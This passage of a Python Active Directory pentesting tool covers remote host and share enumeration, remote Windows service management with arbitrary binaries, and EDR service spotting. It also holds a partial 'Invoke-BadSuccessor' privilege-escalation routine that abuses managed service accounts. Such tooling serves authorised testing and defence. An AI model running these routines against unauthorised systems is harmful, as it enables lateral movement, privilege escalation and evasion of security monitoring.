			return entries
		finally:
			eq.disconnect()

	def get_netcomputerinfo(self,
		computer_name,
		username=None,
		password=None,
		domain=None,
		lmhash=None,
		nthash=None,
		port=445,
		args=None
	):
		wkst = _lazy('wkst')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)

		if username and not (password or lmhash or nthash):
			logging.error("[Get-NetComputerInfo] Password or hash is required when specifying a username")
			return

		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\wkssvc]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\wkssvc]', 'set_host': True},
		}

		computer_name = self._resolve_host(computer_name)
		if not computer_name:
			return

		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % computer_name
		
		dce = self.conn.connectRPCTransport(
			host=computer_name,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			stringBindings=stringBinding,
			interface_uuid=wkst.MSRPC_UUID_WKST
		)

		if not dce:
			logging.error("[Get-ComputerInfo] Failed to connect to %s" % (computer_name))
			return

		entries = []
		attributes = {}
		try:
			resp = wkst.hNetrWkstaGetInfo(dce, 100)
			attributes = {
				"ComputerName": resp['WkstaInfo']['WkstaInfo100']['wki100_computername'][:-1],
				"Langroup": resp['WkstaInfo']['WkstaInfo100']['wki100_langroup'][:-1],
				"VersionMajor": resp['WkstaInfo']['WkstaInfo100']['wki100_ver_major'],
				"VersionMinor": resp['WkstaInfo']['WkstaInfo100']['wki100_ver_minor'],
				"PlatformId": resp['WkstaInfo']['WkstaInfo100']['wki100_platform_id'],
				"WindowsVersion": resolve_windows_version(resp['WkstaInfo']['WkstaInfo100']['wki100_ver_major'], resp['WkstaInfo']['WkstaInfo100']['wki100_ver_minor']),
			}
		except Exception as e:
			if 'BROKEN PIPE' in str(e).upper():
				logging.error('[Get-ComputerInfo] Connection failed - skipping host!')
				return
			elif 'ACCESS_DENIED' in str(e).upper():
				logging.error('[Get-ComputerInfo] Access denied - you must be admin to enumerate sessions this way')
				return
			else:
				raise
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

		dcom, wmi_conn = None, None
		try:
			dcom, wmi_conn = self.conn.init_wmi_session(computer_name)
			if not dcom or not wmi_conn:
				logging.warning(f"[Get-ComputerInfo] Failed to initialize WMI session for {computer_name}. Skipping and use RPC instead...")
			else:
				OperatingSystem = wmi_conn.ExecQuery('SELECT * from Win32_OperatingSystem')
				Processor = wmi_conn.ExecQuery('SELECT * from Win32_Processor')
				ComputerSystem = wmi_conn.ExecQuery('SELECT * from Win32_ComputerSystem')
				NetworkCard = wmi_conn.ExecQuery('SELECT * from Win32_NetworkAdapterConfiguration')
				while True:
					try:
						os_obj = OperatingSystem.Next(0xffffffff, 1)[0]
						processor_obj = Processor.Next(0xffffffff, 1)[0]
						computer_system_obj = ComputerSystem.Next(0xffffffff, 1)[0]
						network_card_obj = NetworkCard.Next(0xffffffff, 1)[0]
						os_props = dict(os_obj.getProperties())
						processor_props = dict(processor_obj.getProperties())
						computer_system_props = dict(computer_system_obj.getProperties())
						network_card_props = dict(network_card_obj.getProperties())
						name_split = os_props['Name']['value'].split('|') if 'Name' in os_props and os_props['Name']['value'] else ["", "", ""]
						attributes.update({
							"Host Name": os_props.get('CSName', {}).get('value', ''),
							"OS Name": os_props.get('Caption', {}).get('value', ''),
							"OS Version": os_props.get('Version', {}).get('value', '') + " Build " + os_props.get('BuildNumber', {}).get('value', ''),
							"OS Manufacturer": os_props.get('Manufacturer', {}).get('value', ''),
							"OS Configuration": '',
							"OS Build Type": os_props.get('BuildType', {}).get('value', ''),
							"Registered Owner": os_props.get('RegisteredUser', {}).get('value', ''),
							"Registered Organization": os_props.get('Organization', {}).get('value', ''),
							"Product ID": os_props.get('SerialNumber', {}).get('value', ''),
							"Original Install Date": wmi_time_to_str(os_props.get('InstallDate', {}).get('value', '')),
							"System Boot Time": wmi_time_to_str(os_props.get('LastBootUpTime', {}).get('value', '')),
							"System Manufacturer": computer_system_props.get('Manufacturer', {}).get('value', ''),
							"System Model": computer_system_props.get('Model', {}).get('value', ''),
							"System Type": os_props.get('OSArchitecture', {}).get('value', ''),
							"Processor(s)": processor_props.get('Name', {}).get('value', ''),
							"BIOS Version": os_props.get('Manufacturer', {}).get('value', '') + " " + os_props.get('Version', {}).get('value', ''),
							"Windows Directory": os_props.get('WindowsDirectory', {}).get('value', ''),
							"System Directory": os_props.get('SystemDirectory', {}).get('value', ''),
							"Boot Device": os_props.get('BootDevice', {}).get('value', ''),
							"System Locale": lcid_to_locale(os_props.get('Locale', {}).get('value', '')) or os_props.get('Locale', {}).get('value', ''),
							"Input Locale": lcid_to_locale(os_props.get('UserLocale', {}).get('value', '')) or os_props.get('UserLocale', {}).get('value', ''),
							"Time Zone": resolve_time_zone(os_props.get('CurrentTimeZone', {}).get('value', '')),
							"Total Physical Memory": "%s MB" % kb_to_mb_str(os_props.get('TotalVisibleMemorySize', {}).get('value', '')),
							"Available Physical Memory": "%s MB" % kb_to_mb_str(os_props.get('FreePhysicalMemory', {}).get('value', '')),
							"Virtual Memory: Max Size": "%s MB" % kb_to_mb_str(os_props.get('TotalVirtualMemorySize', {}).get('value', '')),
							"Virtual Memory: Available": "%s MB" % kb_to_mb_str(os_props.get('FreeVirtualMemory', {}).get('value', '')),
							"Virtual Memory: In Use": "%s MB" % kb_to_mb_str(os_props.get('TotalVirtualMemorySize', {}).get('value', '')),
							"Page File Location(s)": os_props.get('PageFile', {}).get('value', ''),
							"Domain": computer_system_props.get('Domain', {}).get('value', ''),
							"Logon Server": computer_system_props.get('Name', {}).get('value', ''),
							"Network Card(s)": network_card_props.get('Description', {}).get('value', ''),
						})
					except (IndexError, Exception) as e:
						from impacket.dcerpc.v5.dcom.wmi import DCERPCSessionError
						if isinstance(e, DCERPCSessionError):
							if hasattr(e, 'error_code') and e.error_code == 0x1:
								break
							elif hasattr(e, 'error_code') and e.error_code == 0x80041003:
								break
						if isinstance(e, IndexError):
							break
						else:
							raise
		except Exception as e:
			if self.args.stack_trace:
				raise

			if 'WBEM_E_ACCESS_DENIED' in str(e) or '0x80041003' in str(e):
				logging.warning(f"[Get-ComputerInfo] Access denied - you must be admin to enumerate sessions this way. Skipping...")
				return
			else:
				logging.error(f"[Get-ComputerInfo] WMI query failed: {e}")
		finally:
			if dcom is not None or wmi_conn is not None:
				self.conn.disconnect_wmi_session(dcom=dcom, wmi_conn=wmi_conn)

		entries.append({
			"attributes": attributes
		})

		return entries

	def get_netshare(self, args):
		SMBClient = _lazy('SMBClient')
		host_inp = args.computer if hasattr(args, 'computer') and args.computer else getattr(args, 'computername', None)
		host = self._resolve_host(host_inp, getattr(args, 'server', None))

		if not host:
			logging.error(f"[Get-NetShare] Host not found")
			return

		client = self.conn.init_smb_session(host)

		if not client:
			logging.error("[Get-NetShare] Failed to connect to %s" % (host))
			return
		
		smbclient = SMBClient(client)
		shares = smbclient.shares()
		entries = []
		for i in range(len(shares)):
			entry = {
				"Name": None,
				"Remark": None,
				"Address": None,
			}
			entry["Name"] = shares[i]['shi1_netname'][:-1]
			entry["Remark"] = shares[i]['shi1_remark'][:-1]
			entry["Address"] = host
			entries.append(
				{
					"attributes": dict(entry)
				}
			)

		return entries

	def remove_netservice(self,
		computer_name,
		service_name,
		port=445
	):
		NULL = _lazy('NULL')
		scmr = _lazy('scmr')
		if not computer_name or not service_name:
			if self.args.stack_trace:
				raise ValueError("[Remove-NetService] Computer name, service name, and path are required")
			else:
				logging.error("[Remove-NetService] Computer name, service name, and path are required")
				return False

		service_name = service_name + '\x00' if service_name else NULL

		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
		}

		target = self._resolve_host(computer_name)
		if not target:
			return False
		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % target
		dce = self.conn.connectRPCTransport(
			host=target,
			stringBindings=stringBinding,
			interface_uuid=scmr.MSRPC_UUID_SCMR,
			port=port,
		)

		if not dce:
			logging.error("[Remove-NetService] Failed to connect to %s" % (computer_name))
			return False

		try:
			res = scmr.hROpenSCManagerW(dce)
			scManagerHandle = res['lpScHandle']

			logging.debug(f"[Remove-NetService] Opening service handle {service_name} on {computer_name}")
			resp = scmr.hROpenServiceW(dce, scManagerHandle, service_name)
			serviceHandle = resp['lpServiceHandle']

			scmr.hRDeleteService(dce, serviceHandle)
			logging.info(f"[Remove-NetService] Service {service_name} removed from {computer_name}")

			logging.debug(f"[Remove-NetService] Closing service handle {service_name} on {computer_name}")
			scmr.hRCloseServiceHandle(dce, scManagerHandle)
			return True
		except Exception as e:
			logging.error("[Remove-NetService] %s" % (str(e)))
			return False
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

	def stop_netservice(self,
		computer_name,
		service_name,
		port=445
	):
		NULL = _lazy('NULL')
		scmr = _lazy('scmr')
		if not computer_name or not service_name:
			if self.args.stack_trace:
				raise ValueError("[Stop-NetService] Computer name, service name, and path are required")
			else:
				logging.error("[Stop-NetService] Computer name, service name, and path are required")
				return False

		service_name = service_name + '\x00' if service_name else NULL

		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
		}

		target = self._resolve_host(computer_name)
		if not target:
			return False
		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % target
		dce = self.conn.connectRPCTransport(
			host=target,
			stringBindings=stringBinding,
			interface_uuid=scmr.MSRPC_UUID_SCMR,
			port=port,
		)

		if not dce:
			logging.error("[Stop-NetService] Failed to connect to %s" % (computer_name))
			return False

		try:
			res = scmr.hROpenSCManagerW(dce)
			scManagerHandle = res['lpScHandle']

			logging.debug(f"[Stop-NetService] Opening service handle {service_name} on {computer_name}")
			resp = scmr.hROpenServiceW(dce, scManagerHandle, service_name)
			serviceHandle = resp['lpServiceHandle']

			scmr.hRControlService(dce, serviceHandle, scmr.SERVICE_CONTROL_STOP)
			logging.info(f"[Stop-NetService] Service {service_name} stopped on {computer_name}")

			logging.debug(f"[Stop-NetService] Closing service handle {service_name} on {computer_name}")
			scmr.hRCloseServiceHandle(dce, serviceHandle)
			scmr.hRCloseServiceHandle(dce, scManagerHandle)
			return True
		except Exception as e:
			raise ValueError("[Stop-NetService] %s" % (str(e)))
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

	def start_netservice(self,
		computer_name,
		service_name,
		port=445
	):
		NULL = _lazy('NULL')
		scmr = _lazy('scmr')
		if not computer_name or not service_name:
			if self.args.stack_trace:
				raise ValueError("[Start-NetService] Computer name, service name, and path are required")
			else:
				logging.error("[Start-NetService] Computer name, service name, and path are required")
				return False

		service_name = service_name + '\x00' if service_name else NULL

		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
		}

		target = self._resolve_host(computer_name)
		if not target:
			return False
		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % target
		dce = self.conn.connectRPCTransport(
			host=target,
			stringBindings=stringBinding,
			interface_uuid=scmr.MSRPC_UUID_SCMR,
			port=port,
		)

		if not dce:
			logging.error("[Start-NetService] Failed to connect to %s" % (computer_name))
			return False

		try:
			res = scmr.hROpenSCManagerW(dce)
			scManagerHandle = res['lpScHandle']

			logging.debug(f"[Start-NetService] Opening service handle {service_name} on {computer_name}")
			resp = scmr.hROpenServiceW(dce, scManagerHandle, service_name)
			serviceHandle = resp['lpServiceHandle']

			scmr.hRStartServiceW(dce, serviceHandle)
			logging.info(f"[Start-NetService] Service {service_name} started on {computer_name}")

			logging.debug(f"[Start-NetService] Closing service handle {service_name} on {computer_name}")
			scmr.hRCloseServiceHandle(dce, serviceHandle)
			scmr.hRCloseServiceHandle(dce, scManagerHandle)
			return True
		except Exception as e:
			raise ValueError("[Start-NetService] %s" % (str(e)))
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

	@staticmethod
	def _encrypt_service_password(dce, conn, target, password):
		NULL = _lazy('NULL')
		encryptSecret = _lazy('encryptSecret')
		if not password:
			return NULL
		smb_conn = None
		try:
			rpc_transport = dce.get_rpc_transport()
			if rpc_transport is not None and hasattr(rpc_transport, 'get_smb_connection'):
				smb_conn = rpc_transport.get_smb_connection()
		except Exception:
			smb_conn = None
		if not smb_conn:
			smb_conn = conn.init_smb_session(target)
		if not smb_conn:
			raise RuntimeError(f"Failed to obtain SMB session key for {target}")
		key = smb_conn.getSessionKey()
		try:
			encoded = (password + '\x00').encode('utf-16le')
		except UnicodeDecodeError:
			encoded = (password + '\x00').decode(sys.getfilesystemencoding()).encode('utf-16le')
		return encryptSecret(key, encoded)

	def add_netservice(self,
		computer_name,
		service_name,
		display_name,
		binary_path,
		service_type=None,
		start_type=None,
		delayed_start=False,
		error_control=None,
		service_start_name=None,
		password=None,
		port=445
	):

		NULL = _lazy('NULL')
		scmr = _lazy('scmr')
		if not computer_name or not service_name:
			if self.args.stack_trace:
				raise ValueError("[Add-NetService] Computer name, service name, and path are required")
			else:
				logging.error("[Add-NetService] Computer name, service name, and path are required")
				return False

		service_name = service_name + '\x00' if service_name else NULL
		display_name = display_name + '\x00' if display_name else NULL
		binary_path = binary_path + '\x00' if binary_path else NULL
		service_type = scmr.SERVICE_WIN32_OWN_PROCESS if service_type is None else int(service_type)
		start_type = scmr.SERVICE_AUTO_START if start_type is None else int(start_type)
		error_control = scmr.SERVICE_ERROR_IGNORE if error_control is None else int(error_control)
		service_start_name = service_start_name + '\x00' if service_start_name else NULL

		if delayed_start and start_type != scmr.SERVICE_AUTO_START:
			logging.warning(f"[Add-NetService] Delayed start is only supported for auto-start services.")
			return False

		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
		}

		target = self._resolve_host(computer_name)
		if not target:
			return False
		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % target
		dce = self.conn.connectRPCTransport(
			host=target,
			stringBindings=stringBinding,
			interface_uuid=scmr.MSRPC_UUID_SCMR,
			port=port,
		)

		if not dce:
			logging.error("[Add-NetService] Failed to connect to %s" % (computer_name))
			return False

		try:
			encrypted_password = self._encrypt_service_password(dce, self.conn, target, password)
			res = scmr.hROpenSCManagerW(dce)
			scManagerHandle = res['lpScHandle']

			resp = scmr.hRCreateServiceW(
				dce,
				scManagerHandle,
				service_name,
				display_name,
				dwServiceType=service_type,
				dwStartType=start_type,
				dwErrorControl=error_control,
				lpBinaryPathName=binary_path,
				lpServiceStartName=service_start_name,
				lpPassword=encrypted_password
			)
			if resp['ErrorCode'] != 0:
				logging.error(f"[Add-NetService] Failed to add service {service_name} to {computer_name}: {resp['ErrorMessage']}")
				return False

			logging.info(f"[Add-NetService] Service {service_name} added to {computer_name}")

			if delayed_start:
				try:
					serviceHandle = resp['lpServiceHandle']
					request = scmr.RChangeServiceConfig2W()
					request['hService'] = serviceHandle
					request['Info']['dwInfoLevel'] = 3
					request['Info']['Union']['tag'] = 3
					request['Info']['Union']['psda']['fDelayedAutostart'] = 1
					resp = dce.request(request)
					
					if resp['ErrorCode'] != 0:
						logging.error(f"[Add-NetService] Failed to enable delayed auto-start for {service_name} on {computer_name}: {resp['ErrorMessage']}")

					logging.info(f"[Add-NetService] Enabled delayed auto-start for {service_name} on {computer_name}")
				except Exception as e:
					logging.error(f"[Add-NetService] {str(e)}")

			logging.debug(f"[Add-NetService] Closing service handle {service_name} on {computer_name}")
			scmr.hRCloseServiceHandle(dce, scManagerHandle)
			return True
		except Exception as e:
			raise ValueError("[Add-NetService] %s" % (str(e)))
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

	def set_netservice(self,
		computer_name,
		service_name,
		display_name=None,
		binary_path=None,
		service_type=None,
		start_type=None,
		delayed_start=False,
		error_control=None,
		service_start_name=None,
		password=None,
		port=445
	):
		NULL = _lazy('NULL')
		scmr = _lazy('scmr')
		if not computer_name or not service_name:
			if self.args.stack_trace:
				raise ValueError("[Set-NetService] Computer name, service name, and path are required")
			else:
				logging.error("[Set-NetService] Computer name, service name, and path are required")
				return False

		if delayed_start and start_type != scmr.SERVICE_AUTO_START:
			logging.warning(f"[Set-NetService] Delayed start is only supported for auto-start services.")
			return False

		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
		}

		target = self._resolve_host(computer_name)
		if not target:
			return False
		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % target
		dce = self.conn.connectRPCTransport(
			host=target,
			stringBindings=stringBinding,
			interface_uuid=scmr.MSRPC_UUID_SCMR,
			port=port,
		)

		if not dce:
			logging.error("[Set-NetService] Failed to connect to %s" % (computer_name))
			return False

		try:
			res = scmr.hROpenSCManagerW(dce)
			scManagerHandle = res['lpScHandle']

			# Open service handle
			logging.debug(f"[Set-NetService] Opening service handle {service_name} on {computer_name}")
			resp = scmr.hROpenServiceW(dce, scManagerHandle, service_name + '\x00')
			serviceHandle = resp['lpServiceHandle']

			display = display_name + '\x00' if display_name else NULL
			binary_path = binary_path + '\x00' if binary_path else NULL
			service_type = scmr.SERVICE_NO_CHANGE if service_type is None else int(service_type)
			start_type = scmr.SERVICE_NO_CHANGE if start_type is None else int(start_type)
			delayed_start = delayed_start if delayed_start else False
			error_control = scmr.SERVICE_ERROR_IGNORE if error_control is None else int(error_control)
			service_start_name = service_start_name + '\x00' if service_start_name else NULL
			encrypted_password = self._encrypt_service_password(dce, self.conn, target, password)

			logging.debug(f"[Set-NetService] Changing service config {service_name} on {computer_name}")

			scmr.hRChangeServiceConfigW(
				dce, 
				serviceHandle,
				service_type,
				start_type,
				error_control,
				binary_path,
				NULL,
				NULL,
				NULL,
				0,
				service_start_name,
				encrypted_password,
				0,
				display
			)

			if delayed_start:
				try:
					request = scmr.RChangeServiceConfig2W()
					request['hService'] = serviceHandle
					request['Info']['dwInfoLevel'] = 3
					request['Info']['Union']['tag'] = 3
					request['Info']['Union']['psda']['fDelayedAutostart'] = 1
					resp = dce.request(request)
					
					if resp['ErrorCode'] != 0:
						logging.error(f"[Set-NetService] Failed to enable delayed auto-start for {service_name} on {computer_name}: {resp['ErrorMessage']}")

					logging.info(f"[Set-NetService] Enabled delayed auto-start for {service_name} on {computer_name}")
				except Exception as e:
					logging.error(f"[Set-NetService] {str(e)}")

			logging.info(f"[Set-NetService] Service config changed {service_name} on {computer_name}")

			logging.debug(f"[Set-NetService] Closing service handle {service_name} on {computer_name}")
			scmr.hRCloseServiceHandle(dce, serviceHandle)
			scmr.hRCloseServiceHandle(dce, scManagerHandle)

			return True
		except Exception as e:
			raise ValueError("[Set-NetService] %s" % (str(e)))
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

	def get_netservice(self,
		computer_name,
		port=445,
		name=None,
		is_running=None,
		is_stopped=None,
		raw=False
	):

		EDR = _lazy('EDR')
		scmr = _lazy('scmr')
		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\svcctl]', 'set_host': True},
		}


		target = self._resolve_host(computer_name)
		if not target:
			return False
		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % target
		dce = self.conn.connectRPCTransport(
			host=target,
			stringBindings=stringBinding,
			interface_uuid=scmr.MSRPC_UUID_SCMR,
			port=port,
		)
		
		if not dce:
			logging.error("[Get-NetService] Failed to connect to %s" % (computer_name))
			return False

		try:
			# open service handle
			res = scmr.hROpenSCManagerW(dce)
			scManagerHandle = res['lpScHandle']

			if name:
				ans = scmr.hROpenServiceW(dce, scManagerHandle, name + '\x00')
				serviceHandle = ans['lpServiceHandle']

				config = {}
				logging.debug(f"[Get-NetService] Querying service config for {name} on {computer_name}")
				resp = scmr.hRQueryServiceConfigW(dce, serviceHandle)
				config['attributes'] = {}
				config['attributes']['ServiceName'] = name
				config['attributes']['DisplayName'] = resp['lpServiceConfig']['lpDisplayName'][:-1]
				config['attributes']['StartType'] = SERVICE_START_TYPE(resp['lpServiceConfig']['dwStartType']).to_str() if not raw else resp['lpServiceConfig']['dwStartType']
				config['attributes']['ErrorControl'] = SERVICE_ERROR_CONTROL(resp['lpServiceConfig']['dwErrorControl']).to_str() if not raw else resp['lpServiceConfig']['dwErrorControl']
				config['attributes']['BinaryPath'] = resp['lpServiceConfig']['lpBinaryPathName'][:-1] if not raw else resp['lpServiceConfig']['lpBinaryPathName']
				config['attributes']['ServiceType'] = SERVICE_TYPE(resp['lpServiceConfig']['dwServiceType']).to_str() if not raw else resp['lpServiceConfig']['dwServiceType']
				config['attributes']['Dependencies'] = resp['lpServiceConfig']['lpDependencies'][:-1]
				config['attributes']['ServiceStartName'] = resp['lpServiceConfig']['lpServiceStartName'][:-1]

				logging.debug(f"[Get-NetService] Querying service status for {name} on {computer_name}")
				resp = scmr.hRQueryServiceStatus(dce, serviceHandle)
				config['attributes']['Status'] = SERVICE_STATUS(resp['lpServiceStatus']['dwCurrentState']).to_str() if not raw else resp['lpServiceStatus']['dwCurrentState']
				config['attributes']['Win32ExitCode'] = SERVICE_WIN32_EXIT_CODE(resp['lpServiceStatus']['dwWin32ExitCode']).to_str() if not raw else resp['lpServiceStatus']['dwWin32ExitCode']
				config['attributes']['ServiceSpecificExitCode'] = resp['lpServiceStatus']['dwServiceSpecificExitCode']
				config['attributes']['CheckPoint'] = resp['lpServiceStatus']['dwCheckPoint']
				config['attributes']['WaitHint'] = resp['lpServiceStatus']['dwWaitHint']

				return [config]
			else:
				resp = scmr.hREnumServicesStatusW(dce, scManagerHandle)

		except Exception as e:
			raise ValueError("[Get-NetService] %s" % (str(e)))
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

		edr = EDR()
		entries = []
		
		try:
			for i in range(len(resp)):
				state = resp[i]['ServiceStatus']['dwCurrentState']
				service_name = resp[i]['lpServiceName'][:-1]
				displayname = resp[i]['lpDisplayName'][:-1]

				if is_running and not state == scmr.SERVICE_RUNNING:
					continue
				elif is_stopped and not state == scmr.SERVICE_STOPPED:
					continue

				if edr.service_exist(service_name):
					service_name = f"{bcolors.WARNING}{service_name}{bcolors.ENDC}"
					displayname = f"{bcolors.WARNING}{displayname}{bcolors.ENDC}"

				entry = {
					"Name": service_name,
					"DisplayName": displayname,
					"Status": "UNKNOWN",
				}
				if state == scmr.SERVICE_CONTINUE_PENDING:
				   entry["Status"] = "CONTINUE PENDING"
				elif state == scmr.SERVICE_PAUSE_PENDING:
				   entry["Status"] = "PAUSE PENDING"
				elif state == scmr.SERVICE_PAUSED:
					entry["Status"] = "PAUSED"
				elif state == scmr.SERVICE_RUNNING:
				   entry["Status"] = f"{bcolors.OKGREEN}RUNNING{bcolors.ENDC}"
				elif state == scmr.SERVICE_START_PENDING:
				   entry["Status"] = "START PENDING"
				elif state == scmr.SERVICE_STOP_PENDING:
				   entry["Status"] = "STOP PENDING"
				elif state == scmr.SERVICE_STOPPED:
				   entry["Status"] = f"{bcolors.FAIL}STOPPED{bcolors.ENDC}"

				entries.append(
					{
						"attributes": dict(entry)
					}
				)

			logging.debug("[Get-NetService] Total services found: %d" % len(resp))
		except IndexError:
			logging.error("[Get-NetService] Error enumerating service")
			return

		return entries

	def invoke_messagebox(self, identity=None, session_id=None, title=None, message=None, style=MSGBOX_TYPE.MB_OKCANCEL, timeout=0, dontwait=True, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		TSHandler = _lazy('TSHandler')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)
		if args:
			if session_id is None and hasattr(args, 'session_id'):
				session_id = args.session_id
			if title is None and hasattr(args, 'title'):
				title = args.title
			if message is None and hasattr(args, 'message'):
				message = args.message

		if username and not (password or lmhash or nthash):
			logging.error("[Invoke-MessageBox] Password or hash is required when specifying a username")
			return

		identity = self._resolve_host(identity)
		if not identity:
			return False
		smbConn = self.conn.init_smb_session(
			identity,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			show_exceptions=False
		)

		if not smbConn:
			logging.debug(f"[Invoke-MessageBox] Failed SMB connection to {identity}")
			return False

		if not title or not message:
			logging.error("[Invoke-MessageBox] Title and message are required")
			return False

		if session_id is None:
			sessions = self.get_netterminalsession(identity=identity, username=username, password=password, domain=domain, lmhash=lmhash, nthash=nthash, port=port, args=args)
			if not sessions:
				logging.error("[Invoke-MessageBox] No sessions found")
				return False
			
			print("\nAvailable sessions:")
			for i, session in enumerate(sessions):
				print(f"{i}: SessionID {session['attributes']['ID']} - {session['attributes']['SessionName']} ({session['attributes']['State']}) - {session['attributes']['Username']}")
			
			try:
				choice = int(input("\nSelect session to send message (number): "))
				if 0 <= choice < len(sessions):
					session_id = int(sessions[choice]['attributes']['ID'])
				else:
					logging.error("[Invoke-MessageBox] Invalid session selection")
					return False
			except (ValueError, KeyboardInterrupt):
				logging.error("[Invoke-MessageBox] Invalid input or operation cancelled")
				return False

		ts = TSHandler(smb_connection=smbConn, target_ip=identity, doKerberos=self.use_kerberos, stack_trace=self.args.stack_trace)
		pulResponse, success = ts.do_msg(session_id=session_id, title=title, message=message, style=style, timeout=timeout, dontwait=dontwait)
		if success:
			logging.info(f"[Invoke-MessageBox] Successfully sent message to session {session_id} on {identity}")
		else:
			logging.error(f"[Invoke-MessageBox] Failed to send message to session {session_id} on {identity}")
		return success

	def invoke_badsuccessor(self, identity=None, dmsaname=None, principalallowed=None, targetidentity=None, basedn=None, force=False, no_delete=False, nocache=False, args=None):
		MSA = _lazy('MSA')
		Principal = _lazy('Principal')
		constants = _lazy('constants')
		getKerberosTGT = _lazy('getKerberosTGT')
		if args:
			if dmsaname is None and hasattr(args, 'dmsaname') and args.dmsaname:
				dmsaname = args.dmsaname
			if principalallowed is None and hasattr(args, 'principalallowed') and args.principalallowed:
				principalallowed = args.principalallowed
			if targetidentity is None and hasattr(args, 'targetidentity') and args.targetidentity:
				targetidentity = args.targetidentity
			if basedn is None and hasattr(args, 'basedn') and args.basedn:
				basedn = args.basedn
			if force is None and hasattr(args, 'force'):
				force = args.force
			if hasattr(args, 'no_delete'):
				no_delete = args.no_delete
			if hasattr(args, 'nocache'):
				nocache = args.nocache
		
		if not dmsaname:
			dmsaname = get_random_name(service_account=True)
		if not principalallowed:
			principalallowed = self.conn.username

		# add mirrored value to the target identity
		# msDS_SupersededManagedServiceAccountLink = DMSA_DN
		# msDS-SupersededAccountState = 2

		# add dmsa account if not exists
		using_existing_dmsa = False
		dmsa_entries = self.get_domaindmsa(identity=dmsaname, properties=['sAMAccountName', 'distinguishedName', 'msDS-GroupMSAMembership'], raw=True)
		dmsa_dn = None
		if len(dmsa_entries) == 1:
			dmsaname = dmsa_entries[0].get("attributes", {}).get("sAMAccountName")
			dmsa_dn = dmsa_entries[0].get("attributes", {}).get("distinguishedName")
			group_membership_sd = dmsa_entries[0].get("attributes", {}).get("msDS-GroupMSAMembership")
			group_membership_sids = MSA.read_acl(group_membership_sd)
			principalallowed_entries = self.get_domainobject(identity=principalallowed, properties=['objectSid'])
			if len(principalallowed_entries) == 0:
				logging.error(f"[Invoke-BadSuccessor] Principal {principalallowed} not found")
				return False
			elif len(principalallowed_entries) > 1:
				logging.error(f"[Invoke-BadSuccessor] More than one principal {principalallowed} found. Use DN instead.")
				return False
			principalallowed_sid = principalallowed_entries[0].get("attributes", {}).get("objectSid")
			if not principalallowed_sid:
				logging.error(f"[Invoke-BadSuccessor] Principal {principalallowed} has no objectSid")
				return False
			if not group_membership_sids or principalallowed_sid not in group_membership_sids:
				logging.warning(f"[Invoke-BadSuccessor] DMSA account {dmsaname} does not allow {principalallowed} to retrieve managed password. Adding...")
				msa_membership = MSA.add_msamembership(group_membership_sd, principalallowed_sid)
				succeeded = self.ldap_session.modify(dmsa_dn, {'msDS-GroupMSAMembership': [(ldap3.MODIFY_REPLACE, [msa_membership])]})
				if not succeeded:
					logging.error(f"[Invoke-BadSuccessor] Failed to add {principalallowed} to DMSA account {dmsaname}")
					return False
			logging.warning(f"[Invoke-BadSuccessor] Using existing DMSA account {dmsaname}")
			using_existing_dmsa = True
		elif len(dmsa_entries) > 1:
			logging.error(f"[Invoke-BadSuccessor] More than one DMSA account {dmsaname} found. Use DN instead")
			return

		if not basedn and not using_existing_dmsa:
			logging.warning(f"[Invoke-BadSuccessor] No basedn provided. Searching for writable OU in {self.root_dn}...")
			writable_ous = self.get_domainou(
				properties = ['distinguishedName'],
				writable=True,
				no_cache=nocache
			)
			if len(writable_ous) == 0:
				logging.error(f"[Invoke-BadSuccessor] No writable OU found. Using base DN {self.root_dn}")
				basedn = self.root_dn
			elif len(writable_ous) > 1:
				c_key = 0
				logging.warning('[Invoke-BadSuccessor] We have more than one writable OU. Please choose one that is writable')
				cnt = 0
				for ou in writable_ous:
					print(f"{cnt}: {ou['attributes']['distinguishedName']}")
					cnt += 1
				while True:
					try:
						c_key = int(input(">>> Your choice: "))
						if c_key in range(len(writable_ous)):
							break
					except Exception:
						pass
				basedn = writable_ous[c_key]['attributes']['distinguishedName']
			else:
				try:
					if not force:
						confirm = input(f"[Invoke-BadSuccessor] Found writable OU: {writable_ous[0]['attributes']['distinguishedName']}. Use this OU? [Y/n]: ").strip().lower()
						if confirm in ['n', 'no']:
